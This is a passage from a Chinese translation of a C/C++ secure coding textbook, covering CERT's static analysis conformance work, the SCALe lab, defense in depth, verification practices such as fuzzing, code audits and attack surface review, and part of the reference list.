不幸的是，不同供应商对静态分析在安全领域的应用是以临时方式进行的，导致对重要安全问题的覆盖不一致。例如，最近的一项研究[Landwehr 2008]发现，210个测试用例中有超过40%的测试用例未被所有五个C和C++源代码分析工具诊断出来，而只有7.2%的测试用例被所有五个工具成功诊断，如图9.11所示。NIST静态分析工具博览会（SATE）也表明，为静态分析工具制定全面的分析标准是有问题的，因为对于什么构成真实或误报存在许多不同的观点[Okun 2009]。

![](img/306ff08bf9633cc820247ee762b7c9da_307_0.png)

### 图9.11. C和C++“广度”用例覆盖（来源：[Landwehr 2008]）

为解决这些问题，WG14 C标准委员会正在制定ISO/IEC TS 17961，_C安全编码规则_ [Seacord 2012a]。这项技术规范为分析器（包括希望诊断超出语言标准要求的不安全代码的静态分析工具和C语言编译器）定义了规则。TS 17961列举了安全编码规则，并要求分析引擎诊断这些规则的违规情况，作为符合此规范的要求。所有这些规则旨在通过静态分析来强制执行。这些规则可以以实现依赖的方式扩展，这为任何符合规范的静态分析实现的客户提供了最低覆盖保证。这些规则不依赖源代码注释或对程序员意图的假设。但是，符合规范的实现可以利用注释来告知分析器。成功采用这项技术规范将提供更统一的安全问题覆盖，包括在NIST SATE中遇到的许多问题。

分析器是受信任的进程，这意味着开发人员依赖其输出。因此，开发人员必须确保这种信任不是错付的。为了赢得这种信任，分析器供应商理想情况下应运行适当的验证测试。CERT正在协调开发TS 17961的符合性测试套件，该套件可免费用于任何用途。¹⁰ 当前套件在Linux（Ubuntu）和OS X上运行，并已与GCC（4.4.6、4.6.1和4.6.3）、Coverity 6.0.1、Clang 3.0和Splint 3.1.2进行了测试。套件的C部分（报告器）已在Linux和OS X上使用GCC和Clang构建。该套件由测试驱动程序、显示结果的报告器以及一组工具组成，这些工具构建测试列表结构并验证测试文件中的诊断行号和文档是否一致（用于编辑测试或添加新测试）。共有144个测试文件，涵盖45条规则。

- 10. https://github.com/SEI-CERT/sevs.

## 源代码分析实验室（SCALe）

_CERT安全编码标准_（如第9.3节所述）定义了一组安全编码规则。这些规则用于消除导致常用软件开发语言出现漏洞的编码错误，以及其他可能可被利用的未定义行为。源代码分析实验室（SCALe）[Seacord 2012b]可用于测试软件应用程序是否符合_CERT C安全编码标准_ [Seacord 2008]。尽管此版本的标准是为C99开发的，但大多数规则可以应用于用其他版本的C编程语言或C++编写的程序。用这些编程语言编写的程序可能符合此标准，但可能以SCALe未评估的其他方式存在不足。

SCALe分析开发人员的源代码，并提供详细的发现报告以指导代码修复。在开发人员解决了这些发现，并且SCALe团队确定产品版本符合标准后，CERT会向开发人员颁发证书，并将系统列入符合标准的系统注册表中。因此，SCALe可以用作衡量软件系统安全性的指标。

SCALe使用多个分析器（包括静态分析工具、动态分析工具和模糊测试）来评估客户端源代码。诊断信息根据其所针对的规则进行过滤，然后由分析师进行评估，以确定其是真实违规还是误报。然后将分析结果报告给开发人员。客户随后可以修复并重新提交软件以供重新评估。重新评估过程完成后，CERT会向客户提供一份报告，详细说明软件对每条安全编码规则的符合性或不符合性。

SCALe中使用多个分析工具，因为分析器往往具有不重叠的功能。例如，有些



工具可能擅长查找与内存相关的缺陷（内存泄漏、使用后释放、空指针解引用），而其他工具可能更擅长查找其他类型的缺陷（未捕获的异常、并发）。即使在查找同一类型的缺陷时（例如，检测固定大小、栈分配数组的越界），不同的分析工具也会发现该缺陷的不同实例。

SCALe 同时使用商业静态分析工具（如 Coverity Prevent、LDRA 和 PCLint）以及开源工具（如 Compass/ROSE）。CERT 为在 Lawrence Livermore National Laboratory 开发的 Compass/ROSE 工具开发了检查器，用于诊断 C 和 C++ 中 The CERT Secure Coding Standards 的违规情况。这些检查器可在 SourceForge 上获得。11

- 11. http://rosecheckers.sourceforge.net/

SCALe 不针对未知的代码相关漏洞、高层设计和架构缺陷、代码的运行环境或代码的可移植性进行测试。符合性测试针对特定软件集进行，该软件由特定实现翻译，并在特定执行环境中执行 [ISO/IEC 2007]。

软件系统的成功符合性测试表明，SCALe 分析未检测到 CERT 安全编码标准定义的规则违规情况。成功的符合性测试并不保证这些规则未被违反，也不保证软件完全且永久安全。符合标准的软件系统可能不安全，例如，如果它们实现了不安全的设计或架构。

符合安全编码标准的软件可能比不符合标准或未经测试的软件系统更安全。然而，尚未进行任何研究来证明或反驳这一说法。

## 防御纵深

防御纵深的理念是使用多种防御策略来管理风险，以便如果一层防御被证明不足，另一层防御可以防止安全缺陷变成可利用的漏洞，并/或限制成功利用的后果。例如，将安全编程技术与安全运行时环境相结合，应能降低部署时代码中残留的漏洞在运行环境中被利用的可能性。

防御纵深的替代方案是依赖单一策略。例如，完全的输入验证理论上可以消除对其他防御的需求。例如，如果所有输入字符串都经过验证具有有效长度，则无需使用带边界的字符串复制操作，strcpy()、memcpy() 及类似操作可以无需顾虑地使用。此外，也无需针对基于栈或堆的溢出提供任何类型的运行时保护，因为没有溢出的机会。

虽然理论上可以使用输入验证来开发和保护小型程序，但对于实际系统来说，这行不通。大型实际程序由程序员团队开发。模块一旦编写，很少保持不变。维护甚至可能在首次向客户交付或初始部署之前就发生。随着时间的推移，这些程序可能会因多种原因被许多程序员修改。在所有这些变化和复杂性中，很难确保仅靠输入验证就能提供完全安全。

多层防御不仅有助于防止运行时被利用，而且在开发和维护期间识别不断变化的假设方面也很有用。

### 9.6. 验证

本节讨论了专门应用于改进应用程序安全性的验证技术，包括渗透测试、模糊测试、代码审计、开发人员指南和检查清单以及独立安全审查。

## 静态分析

很难找到关于静态分析可以发现的缺陷百分比的信息。在 LinkedIn 的 Static Code Analysis 群组讨论中，Coverity 分析架构师 Roger Scott 表示，Coverity Prevent 可能只能发现实际存在缺陷的 20%。这一数字源于 Coverity 致力于将稳定检查器的误报率保持在 20% 以下 [Bessey 2010]。Cadence 工程总监 Elias Fallon 的一份经验报告显示，两个连续版本（IC614 和 IC615）的商业软件产品中客户报告的缺陷 [Fallon 2012]。IC614 版本使用 Coverity Prevent 识别出 314 个静态分析缺陷，使用 Purify 和 Valgrind 识别出 382 个动态分析缺陷。IC615 版本有 0 个 Coverity 缺陷和 0 个 Purify/Valgrind 缺陷。在这种情况下，即使修复了静态和动态分析工具识别的所有缺陷，对客户发现的缺陷的影响也微乎其微。然而，要评估这些被消除的缺陷中有多少可能是潜在漏洞则更加困难，因为这些漏洞通常由攻击者操纵边缘条件引起，而正常用户提供典型值时不太可能测试这些条件。

## 渗透测试

渗透测试通常意味着从攻击者的角度探测应用程序、系统或网络，以寻找潜在漏洞。渗透测试很有用，尤其是当使用架构风险分析来驱动测试时。渗透测试的优势在于，它能很好地了解实际环境中的已部署软件。然而，任何不考虑软件架构的黑盒渗透测试可能都不会发现关于软件风险的任何深入有趣的内容。未能通过现成黑盒测试（当今市场上简单的应用程序安全测试工具所采用的测试）的软件确实很差。这意味着，通过简单的渗透测试很少能揭示系统的真实安全态势，但未能通过简单的现成渗透测试则表明存在严重且令人担忧的疏忽。

测试软件以验证其是否满足安全要求是必不可少的。这种测试包括对其进行严肃的攻击并尝试突破其安全性，以及扫描常见漏洞。如前所述，测试用例可以从威胁模型、攻击模式、滥用案例以及规格和设计中得出。白盒测试和黑盒测试都适用，功能需求和非功能需求的测试也是如此。

## 模糊测试

模糊测试（fuzzing）是一种通过向程序接口输入故意无效和格式错误的数据来查找可靠性问题的方法，这些问题的某些子集可能是漏洞。模糊测试通常是一种蛮力方法，需要大量的测试，使用多种变体和测试轮次。因此，模糊测试通常需要自动化。

模糊测试是发现实现缺陷的几种攻击接口的方法之一。任何应用程序接口（例如，网络、文件输入、命令行、Web 表单等）都可以进行模糊测试。攻击接口的其他方法包括侦察、嗅探和重放、欺骗（有效消息）、泛洪（有效/无效消息）、劫持/中间人攻击、格式错误的消息和消息顺序错误。

模糊测试的目标可能因被测试的接口类型而异。例如，在测试应用程序是否正确处理特定协议时，目标包括查找对截断消息、错误长度值和非法类型代码的处理不当，这些问题可能导致不稳定的协议实现运行。

动态随机输入功能测试（也称为黑盒模糊测试）自 20 世纪 90 年代初以来一直被广泛用于查找软件应用程序中的安全漏洞。例如，Justin Forrester 和 Barton Miller 对 Windows NT 上的 30 多个基于 GUI 的应用程序进行了模糊测试，方法是向它们发送有效键盘和鼠标事件流以及随机 Win32 消息流 [Forrester 2000]。当受到可通过鼠标和键盘生成的随机有效输入时，21% 的测试应用程序崩溃，另外 24% 的应用程序挂起。当受到原始随机 Win32 消息时，所有应用程序都崩溃或挂起。12

- 12. 此报告以及有关模糊测试的更多信息可在 www.cs.wisc.edu/~bart/fuzz/fuzz.html 上找到。

CERT 基础模糊测试框架（BFF）是一种软件测试工具，用于查找在 Linux 和 Mac OS X 平台上运行的应用程序中的缺陷。13 CERT BFF 使用 Sam Hocevar 的 zzuf 工具 14 对应用程序文件接口进行基于变异的黑盒模糊测试 [Hocevar 2007]。zzuf 工具随后执行被测试的应用程序。

- 13. www.cert.org/vuls/ff/bff.html
- 14. http://caea.org/wiki/zzuf

BFF 自动收集以独特方式导致软件崩溃的测试用例以及与崩溃相关的调试信息。BFF 的目标是最大限度地减少软件供应商和安全研究人员高效发现和分析通过模糊测试发现的安全漏洞所需的工作量。CERT 故障观察引擎（FOE）15 为在 Windows 下运行的应用程序执行类似功能。

- 15. www.cert.org/vuls/discovery/foe.html

与自动化白盒模糊测试 [Godefroid 2008] 和动态测试生成 [Molnar 2009] 等更复杂的技术相比，黑盒模糊测试的代码路径覆盖率较低。然而，尽管模糊测试工具和方法论有所进步，但现代软件应用程序中的许多安全漏洞仍在使用这些相对不复杂的技术被发现 [Godefroid 2010; Foote 2011; Dormann 2009, 2012a, 2012b]。因此，比较模糊测试方法论的研究通常建议使用混合方法论以最大限度地提高漏洞发现的效果 [Alhazmi 2005b, Aslani 2008]。CERT 的经验表明，黑盒模糊测试的有效漏洞发现取决于适当工具参数和种子输入的选择。在他们的 2012 年论文中，Allen Householder 和 Jonathan Foote 描述了一种黑盒模糊测试工作流程和一种选择模糊参数的算法，以最大限度地提高发现的唯一应用程序错误数量 [Householder 2012b]。在另一篇论文中，Householder 描述了一种算法，用于高效地恢复与实际软件崩溃无关的模糊输入文件中的按位更改，使其回到原始种子文件中发现的状态。该算法通过消除与正在评估的崩溃不必要的按位更改，降低了分析崩溃测试用例的复杂性 [Householder 2012a]。





ActiveX 控件中的漏洞经常被攻击者用来攻击使用 Microsoft Internet Explorer Web 浏览器的系统。ActiveX 控件中的编程或设计缺陷可能会导致查看特制 Web 页面时执行任意代码。Dranzer 工具 16 使 ActiveX 开发人员能够在发布前测试其控件的漏洞 [Dornmann 2008]。Dranzer 作为 SourceForge 上的开源项目提供。

16 www.cert.org/vuls/discovery/dranzer.htm.

## 代码审计

源代码应针对常见安全缺陷和漏洞进行审计或检查。在查找漏洞时，一个好的方法是识别源代码中程序从不可信来源接受用户输入的所有点，并确保这些输入得到正确验证。任何极易受到安全缺陷影响的 C 库函数都应仔细审查 17

17 避免使用这些函数的另一个好理由是，即使它们不引入漏洞，也需要开发人员和安全分析师进行额外审查。

源代码审计可用于检测所有类别的漏洞，但取决于审计人员的技能、耐心和毅力。然而，某些漏洞可能难以检测。例如，在 `lprm` 程序中检测到了一个缓冲区溢出漏洞，尽管该程序曾针对此类问题进行过审计 [Evans 1998]。

代码审计应始终在安全关键组件（如身份识别和授权系统）上进行。专家评审人员也可能有所帮助，例如，在识别临时性安全或加密实例方面，并可能建议使用既定且经过验证的机制，如专业级加密。

手动检查源代码很重要，但劳动密集且容易出错。源代码审计可以通过扫描源代码中安全缺陷的静态分析工具来补充。

## 开发者指南和检查清单

基于检查清单的设计和代码检查可以执行，以确保设计和实现没有已知问题。例如，检查清单是 TSP-Secure 流程的一部分。

虽然检查清单可以是有用的工具，但也可能被滥用——最常见的情况是向不了解清单中项目真实性质的人提供检查清单。这可能导致遗漏已知问题，或对设计或实现进行不必要或无根据的更改。

检查清单有三个有用的目的。首先，它们作为我们已知事物的提醒，以便我们记得去查找它们。其次，它们用于记录设计或代码已针对哪些问题进行了检查以及这些检查何时进行。第三（也许是最有价值且最容易被忽视的目的），它们作为开发人员之间沟通常见问题的一种手段。

检查清单在不断演变。需要添加新问题。不再出现的旧问题（可能是因为其解决方案已被制度化或技术使其过时）应从检查清单中删除，以免消耗持续的精力。决定哪些项目应保留在检查清单上或从中删除，应基于检查这些项目所需的精力以及实际发现的缺陷数量和严重程度。

## 独立安全审查

独立安全审查在审查的性质和范围上可能有很大差异。安全审查可以是整个重点，也可以是更广泛审查的一个组成部分。独立审查通常由开发团队外部发起。如果做得好，它们可以做出有价值的贡献（对安全）；如果做得不好，它们会分散开发团队的注意力，并导致精力投入到非最佳的方式中。

独立安全审查可以带来更安全的系统。外部评审人员带来独立的视角——例如，在识别和纠正无效假设方面。开发大型复杂系统的程序员往往过于深入而忽略了全局。例如，安全关键型应用程序的开发人员可能会在安全的特定方面投入大量精力，而完全未能解决其他一些易受攻击的区域。有经验的评审人员将熟悉常见错误和最佳实践，并应能提供广泛的视角——识别流程差距、架构中的弱点以及设计和实现中需要额外或特别关注的区域。

独立安全审查也可作为管理工具很有用。委托独立审查并根据审查结果采取行动，可以帮助管理层证明其已履行应有的审慎要求。此外，独立审查提供的额外保证通常能改善组织与监管机构的关系。组织委托独立安全审查的目的是公开审查结果的情况也很常见。当积极的审查结果带来广泛认可的认证时，情况尤其如此。

## 攻击面审查

如第 9.4 节所述，设计阶段对系统攻击面的分析应有助于降低系统暴露度。攻击面是系统的固有属性，与任何漏洞（已知或未知）无关。它也与攻击者的能力和行为无关。攻击面的大小是衡量系统安全性的一个指标。定期测量攻击面使开发人员能够确定攻击面是在增长还是在缩小，在后一种情况下，评估这种攻击增长是否必要。

Pratyusa Manadhata 和 Jeannette Wing [Manadhata 2010] 为系统攻击面开发了一个形式模型，并用它来比较企业级软件系统的不同版本。相同的研究人员证明，开源软件（例如 Firefox 和 ProFTP 服务器）中的大多数补丁都会降低系统的攻击面测量值。

Microsoft 开发并提供了一个免费的攻击面分析器工具，用于记录在基于 Microsoft 的系统上安装新软件时对操作系统攻击面所做的更改 [LaRue 2012]。该工具允许

- 开发人员查看其代码引入 Windows 平台后导致的攻击面变化
- IT 专业人员评估安装组织业务应用程序后的攻击面总体变化
- IT 安全审计人员在威胁风险评审期间评估安装在 Windows 平台上的特定软件的风险
- IT 安全事件响应人员在调查期间更好地了解系统的安全状态（如果在部署阶段对系统进行了基准扫描）

这种分析和比较对系统攻击面影响的能力是 Microsoft SDL 验证阶段的要求。

### 9.7. 总结

许多现有的实践、流程、工具和技术可用于提高开发软件的质量和安全性。这些缓解策略有效性的证据主要是轶事性的，尽管许多可能确实在防止或消除代码中的漏洞方面有效。Steve Lipner 和 Michael Howard 提供了经验证据，表明 SDL 的活动（例如威胁建模）已减少了符合要求的开发工作的安全公告 [Lipner 2005]。

安全编码需要对问题有准确的理解，并统一应用有效的解决方案。安全系统开发要求在整个软件开发生命周期中普遍应用安全编码实践。

正常代码缺陷与漏洞之间存在强相关性 [Alhazmi 2005b]。因此，减少软件缺陷也可以在消除漏洞方面有效（尽管直接针对安全缺陷始终更高效）。

### 9.8. 进一步阅读

CERT C 安全编码标准 [Seacord 2008] 从本书结束的地方继续，定义了一套用于 C 语言安全编码的规则和建议。CERT C 安全编码标准作为参考进行组织，并包含由于篇幅限制无法在本书中包含的其他详细信息。

有关输入验证的更多信息，请阅读 John Viega 和 Matt Messier 的 *C 和 C++ 安全编程食谱* [Viega 2003] 中的“输入验证”章节，以及 David Wheeler 的书 *Linux 和 UNIX HOWTO 安全编程* [Wheeler 2003] 中的“验证所有输入”章节。





## 参考文献

- [Aleph 1996] Aleph One. “为娱乐与利润而粉碎栈。” Phrack 第 7 卷，第 49 期 (1996). www.phrack.org/issues.html?issue=49&id=14.

- [Alexander 2003] Alexander, I. “滥用用例：带有敌意意图的用例。” IEEE 软件 20，第 1 期 (2003): 58–66.

- [Alexandrescu 2010] Alexandrescu, A. D 语言程序设计. 波士顿: 艾迪生-韦斯利, 2010.

- [Alhazmi 2005a] Alhazmi, O. H., and Y. K. Malaiya. “漏洞发现过程建模。” 在第 16 届 IEEE 软件可靠性工程国际研讨会论文集：ISSRE 2005，芝加哥，2005 年 11 月 8–11 日. 洛斯阿拉米托斯, 加利福尼亚州: IEEE 计算机学会出版社, 2005.

- [Alhazmi 2005b] Alhazmi, O., Y. K. Malaiya, and I. K. Ray. 软件系统中的安全漏洞：定量视角 技术报告，CS T&R，AMR05. 科林斯堡: 科罗拉多州立大学计算机科学系, 2005.

- [Allen 2001] Allen, J. H. CERT 系统与网络安全实践指南. 波士顿: 艾迪生-韦斯利, 2001.

- [Amarasinghe 2007] Amarasinghe, S. 第 4 讲，“并发编程。” 6.189 IAP 2007, MIT, 2007. http://groups.csail.mit.edu/cag/p3/lectures/6.189-lecture4-concurrency.pdf.

- [Andersen 2004] Andersen, D., D. M. Cappelli, J. J. Gonzalez, M. Mojtahedzadeh, A. P. Moore, E. Rich, J. M. Sarriugui, T. J. Shimeall, J. M. Stanton, E. A. Weaver, and A. Zagonel. “内部网络威胁问题的系统动力学初步图谱。” 在系统动力学学会第 22 届国际会议论文集，牛津，英格兰，2004 年 7 月 25–29 日. 奥尔巴尼, 纽约: 系统动力学学会, 2004. www.cert.org/archive/pdf/InsiderThreatSystemDynamics.pdf.

- [Anderson 2012] Anderson, R., 等. “网络犯罪成本测量。” 在第 11 届信息安全经济学年度研讨会上发表，2012. http://weis2012.econinfosec.org/papers/Anderson_WEIS2012.pdf.

- [ANSI 1989] ANSI (美国国家标准学会). 信息系统美国国家标准——编程语言 C (X3.159-1989). 华盛顿特区: ANSI, 1989.

- [argp 2012] argp 和 huku. “Pseudomonarchia jemallocum.” Phrack 0x0e, 0x44, phile #0x0a of 0x13 (2012 年 4 月).

- [Aslani 2008] Aslani, M., N. Chung, J. Doherty, N. Stockman, and W. Quach. “黑盒与白盒模糊测试器在查找软件缺陷方面的比较。” 在无处不在的安全技术研究团队 (TRUST) 2008 年秋季会议上发表，纳什维尔, 田纳西州, 2008.

- [AusCERT 2006] 澳大利亚计算机应急响应团队. 澳大利亚计算机犯罪与安全调查, 2006. www.auscert.org.au/render.html?it=2001.

- [Baratloo 2000] Baratloo, A., N. Singh, and T. Tsai. “针对栈粉碎攻击的透明运行时防御。” 在 2000 年 USENIX 年度技术会议论文集，圣地亚哥, 加利福尼亚州, 2000 年 6 月 18–23 日, 第 251–62 页. 伯克利, 加利福尼亚州: USENIX 协会, 2000.

- [Barbic 2007] Barbic, J. “多核架构” (课堂讲义幻灯片), 2007. www.cs.cmu.edu/~fp/courses/15213-s07/lectures/27-multicore.pdf.

- [Barney 2012] Barney, B. 并行计算导论. 利弗莫尔计算，劳伦斯利弗莫尔国家实验室, 2012. https://computing.llnl.gov/tutorials/parallel_comp/.

- [Bass 2013] Bass, L., P. Clements, and R. Kazman. 软件架构实践，第三版. 软件工程 SEI 系列. 波士顿: 艾迪生-韦斯利, 2013.

- [Behrends 2004] Behrends, R., R. Stirewalt, and L. Dillon. “通过使用同步合同避免序列化漏洞。” 在第 19 届自动化软件工程国际会议研讨会上，林茨，奥地利，2004 年 9 月 20–24 日, 第 207–19 页. 维也纳, 奥地利: 奥地利计算机学会, 2004.

- [Bergin 1996] Bergin, T. J., 和 R. G. Gibson，编. 编程语言史，第 2 卷. 里丁, 马萨诸塞州: ACM 出版社/艾迪生-韦斯利, 1996.

- [Bessey 2010] Bessey, A., K. Block, B. Chelf, A. Chou, B. Fulton, S. Hallem, C. Henri-Gros, A. Kamsky, S. McPeak, and D. Engler. “写了几十亿行代码之后：使用静态分析在现实世界中查找缺陷。” ACM 通讯 53，第 2 期 (2010): 66–75.

- [Bier 2011] Bier, N., M. Lovett, and R. Seacord. “信息系统安全教育的在线学习方法。” 在第 15 届信息系统安全教育研讨会论文集，2011 年 6 月 13–15 日，费尔伯恩, 俄亥俄州. 塞弗恩, 马里兰州: CISSSE, 2011.

- [Boehm 2004] Boehm, H.-J. “Boehm-Demers-Weiser” 保守垃圾回收器. 惠普开发公司, 2004. www.hpl.hp.com/personal/Hans_Boehm/gc/04tutorial.pdf.

- [Boehm 2006] Boehm, H.-J., and N. Maclaren. “volatile 是否应获得原子性和线程可见性语义？,” 2006 年 4 月. www.open-std.org/jtc1/sc22/wg21/docs/papers/2006/n2016.html.

- [Boehm 2007] Boehm, H.-J. “并发内存模型对编译器的影响,” 2007 年 8 月. www.open-std.org/jtc1/sc22/wg21/docs/papers/2007/n2338.html.

- [Boehm 2009] Boehm, H.-J., and M. Spertus. “下一代 C++ 标准中的垃圾回收。” 在 2009 年 ACM SIGPLAN 内存管理国际研讨会 (ISMM '09) 论文集，都柏林，爱尔兰，2009 年 6 月 19–20 日, 第 30–38 页. 纽约: ACM 出版社, 2009.

- [Boehm 2012] Boehm H.-J. C++11 及其他语言中的线程和共享变量. 惠普实验室, 2012 年 4 月 20 日. www.hpl.hp.com/personal/Hans_Boehm/misc_slides/sfacm-cleaned.pdf.

- [Bouchareine 2005] Bouchareine, P. _atexit 在内存缺陷中——带有静态链接二进制文件和堆溢出的特定概念证明_, 2005. www.groar.org/expl/intermediate/heap_atexit.txt.

- [Bourque 2005] Bourque, P., and R. Dupuis. 软件工程知识体系指南. 洛斯阿拉米托斯, 加利福尼亚州: IEEE 计算机学会, 2005.

- [Buchanan 2008] Buchanan, E., R. Roemer, H. Shacham, and S. Savage. “当好指令变坏：将面向返回编程推广到 RISC.” 在第 15 届 ACM 计算机与通信安全会议论文集，亚历山德里亚，弗吉尼亚州，2008 年 10 月 27–31 日. 纽约: ACM 出版社, 2008.

- [Bulba 2000] Bulba 和 Kil3r. “绕过 StackGuard 和 StackShield.” Phrack, 第 0xa 卷，第 0x38 期 05.01.2000 0x05[0x10] (2000). http://phrack.org/issues.html?issue=56&id=5.

- [Burley 2011] Burley, D., and M. Bishop. 安全软件教育峰会：最终报告，2011 年 6 月. http://nob.cs.ucdavis.edu/~bishop/notes/2011-sess/2011-sess.pdf.

- [Burrell 2011] Burrell, T. “Visual Studio 11 中的编译器安全增强,” 2011 年 12 月. http://blogs.msdn.com/b/sdl/archive/2011/12/02/security.aspx.

- [Burrell 2012] Burrell, T. “Visual Studio 11 中 /gs 的增强,” 2011 年 1 月. http://blogs.msdn.com/b/sdl/archive/2012/01/26/enhancements-to-gs-in-visual-studio-11.aspx.

- [Callaghan 1995] Callaghan, B., B. Pawlowski, and P. Staubach. IETF RFC 1813 NFS 版本 3 协议规范, 1995 年 6 月. www.ietf.org/rfc/rfc1813.txt.

- [Cappelli 2012] Cappelli, D., A. P. Moore, and R. F. Trzeciak. CERT 内部威胁指南：如何防范、检测和响应信息技术犯罪 (盗窃、破坏、欺诈). 软件工程 SEI 系列. 波士顿: 艾迪生-韦斯利, 2012.

- [Cesare 2000] Cesare, S. “通过 ELF PLT 感染进行共享库调用重定向.” Phrack, 第 0xa 卷，第 0x38 期，05.01.2000，0x07[0x10] (2000). www.phrack.org/issues.html?issue=56&id=7.

- [Chari 2009] Chari, S., S. Halevi, and W. Venema. 你今天想去哪里？通过路径名操作提升特权, 2009 年 3 月. http://domino.watson.ibm.com/library/CyberDig.nsf/papers/234774460318BD03852576710068B0EB/$File/rc24900.pdf.

- [Charney 2003] Charney, S. 斯科特·查尼，微软公司可信赖计算首席战略官，在美国众议院能源与商务委员会贸易、消费者保护小组委员会关于网络安全和消费者数据的听证会上的准备证词：“消费者面临什么风险？," 2003 年 11 月 19 日. www.microsoft.com/en-us/news/exec/charney/11-19testimony.aspx.

- [Chen 2004] Chen, P., M. Dean, D. Ojoko-Adams, H. Osman, L. Lopez, N. Xie, and N. Mead. 系统质量需求工程 (SQUARE) 方法：资产管理系统案例研究 (CMU/SEI-2004-SR-015, ADA431068). 匹兹堡, 宾夕法尼亚州: 卡内基梅隆大学软件工程研究所, 2004. www.sei.cmu.edu/library/abstracts/reports/04sr015.cfm.

- [Choi 2000] Choi S.-E., and E. C. Lewis. “简单多线程程序中常见陷阱研究.” 在 SIGCSE '00：第 31 届 SIGCSE 计算机科学教育技术研讨会论文集，奥斯汀, 德克萨斯州，2000 年 3 月 7–12 日, 第 325–29 页. 纽约: ACM 出版社, 2000.

- [Conover 1999] Conover, M. w00w00 关于堆溢出, 1999. www.cgsecurity.org/exploit/heaptut.txt.

- [Conover 2004] Conover, M., and O. Horowitz. “可靠的 Windows 堆利用.” PowerPoint 演示文稿，CanSecWest，2004 年 4 月 21–23 日.

- [Cowan 2000] Cowan, C., P. Wagle, C. Pu, S. Beattie, and J. Walpole. “缓冲区溢出：十年漏洞的攻击与防御.” 在 DARPA 信息生存性会议与博览会 (DISCEX '00) 论文集，希尔顿黑德岛, 南卡罗来纳州，2000 年 1 月 25–27 日, 第 119–29 页. 洛斯阿拉米托斯, 加利福尼亚州: IEEE 计算机学会, 2000.

- [Cowan 2001] Cowan, C., M. Barringer, S. Beattie, G. Kroah-Hartman, M. Frantzen, and J. Lokier. “FormatGuard：自动防范 printf 格式字符串漏洞.” 在第十届 USENIX 安全研讨会论文集，华盛顿特区，2001 年 8 月 13–17 日, 第 191–99 页. 伯克利, 加利福尼亚州: USENIX 协会, 2001.

- [Cox 1991] Cox, B. J., and Andrew J. Novobilski. 面向对象编程：演化方法. 里丁, 马萨诸塞州: 艾迪生-韦斯利, 1991.

- [CSI 2011] 计算机安全研究所. 第 15 届 2010/2011 年计算机、犯罪与安全调查 2011. https://cours.etsmtl.ca/log619/documents/divers/CSIsurvey2010.pdf.

- [CSIS 2008] 战略与国际问题研究中心 (CSIS). 为第 44 届总统保障网络空间：CSIS 第 44 届总统网络安全委员会报告. 华盛顿特区: CSIS, 2008.

- [CSO 2010] CSO 杂志. 2010 年网络安全观察调查——调查结果. 由 CSO 与美国特勤局、卡内基梅隆大学软件工程研究所 CERT 项目以及德勤合作开展, 2010. http://mkting.csosonline.com/pdf/2010_CyberSecurityWatch.pdf.

- [Dannenberg 2010] Dannenberg, R. B., W. Dormann, D. Keaton, R. C. Seacord, D. Svoboda, A. Volkovitsky, T. Wilson, and T. Plum. “仿佛无限范围整数模型.” 在 2010 年 IEEE 第 21 届软件可靠性工程国际研讨会 (ISSRE '10) 论文集，华盛顿特区, 第 91–100 页. 洛斯阿拉米托斯, 加利福尼亚州: IEEE 计算机学会, 2010.

- [Davis 2003] Davis, N., and J. Mullaney. 团队软件流程 (TSP) 实践：近期结果摘要 (CMU/SEI-2003-TR-014, ADA418430). 匹兹堡, 宾夕法尼亚州: 卡内基梅隆大学软件工程研究所, 2003. www.sei.cmu.edu/library/abstracts/reports/03tr014.cfm.

- [de Kere 2003] de Kere, C. “MSBlast/LovSan 分析,” 2003. http://able2know.org/topic/10489-1.

- [Denning 2000] Denning, D. E. 网络恐怖主义, 2000. www.cs.georgetown.edu/~denning/infosec/cyberterror-GD.doc.

- [Dewhurst 2005] Dewhurst, S. C. C++ 常识：基本中级编程. 波士顿: 艾迪生-韦斯利, 2005.

- [Dhurjati 2006] Dhurjati, D., and V. Adve. “C 语言向后兼容的数组边界检查，开销极低.” 在第 28 届国际软件工程会议 (ICSE) 论文集，2006 年 5 月 20–28 日，上海, 中国, 第 162–71 页. 纽约: ACM 出版社, 2006.

- [Dormann 2008] Dormann, W., and D. Plakosh. 通过自动化模糊测试检测 ActiveX 控件中的漏洞, 2008. www.cert.org/archive/pdf/dranzer.pdf.

- [Dormann 2009] Dormann, W. “VMware VMnc AVI 视频编解码器图像高度堆溢出” (漏洞通告 VU#444213), 2009 年 9 月 5 日. www.kb.cert.org/vuls/id/444513.

- [Dormann 2012a] Dormann, W. “Microsoft Indeo 视频编解码器包含多个漏洞” (漏洞通告 VU#228561), 2012 年 1 月 12 日. www.kb.cert.org/vuls/id/228561.





- [Dormann 2012b] Dormann, W. “Adobe Flash ActionScript AVM2 newfunction 漏洞”（漏洞说明 VU#486225）。2012年1月12日。www.kb.cert.org/vuls/id/486225.

- [Dougherty 2009] Dougherty, C., K. Sayre, R. Seacord, D. Svoboda, and K. Togashi. 安全设计模式 (CMU/SEI-2009-TR-010). 匹兹堡, PA: 卡内基梅隆大学软件工程研究所, 2009. www.sei.cmu.edu/library/abstracts/reports/09tr010.cfm.

- [Dowd 2006] Dowd, M., J. McDonald, and J. Schuh. 软件安全评估的艺术：识别和防止软件漏洞. 波士顿: Addison-Wesley, 2006.

- [Dowd 2007] Dowd, M., N. Mehta, and J. McDonald. 攻破 C++ 应用程序, 2007. www.blackhat.com/presentations/bh-usa-07/Dowd_McDonald_and_Mehta/Whitepaper/bh-usa-07-dowd_mcdonald_and_mehta.pdf.

- [Drepper 2004] Drepper, U. Red Hat Enterprise Linux 中的安全增强（除 SELinux 外）, 2004. http://people.redhat.com/drepper/nosec/sec.pdf.

- [Ellis 1990] Ellis, M. A., and B. Stroustrup. C++ 参考手册注释版. Reading, MA: Addison-Wesley, 1990.

- [Ergonul 2012] Ergonul, M. “研究：NYU Poly 应用程序安全讨论/利用系统调用包装器中的并发漏洞。” 2012年4月。http://howtohack.isis.poly.edu/wiki/Research:NYU_Poly_Application_Security_Discussions/Exploiting_Concurrency_Vulnerabilities_in_System_Call_Wrappers.

- [Etho 2000] Etho, H., and K. Yoda. “防范栈溢出攻击。” IBM 研究部, 东京研究实验室, 2004. www.research.ibm.com/trl/projects/security/ssp/main.html.

- [Evans 1998] Evans, C. “'lprm' 中的恶意安全漏洞”（Bugtraq 存档）, 1998. http://copilotco.com/mail-archives/bugtraq/1998/msg00628.html.

- [Evans 2006] Evans, J. A. 可扩展并发 malloc(3) 实现 for FreeBSD, 2006. http://people.freebsd.org/~jasone/jemalloc/bsdcan2006/jemalloc.pdf.

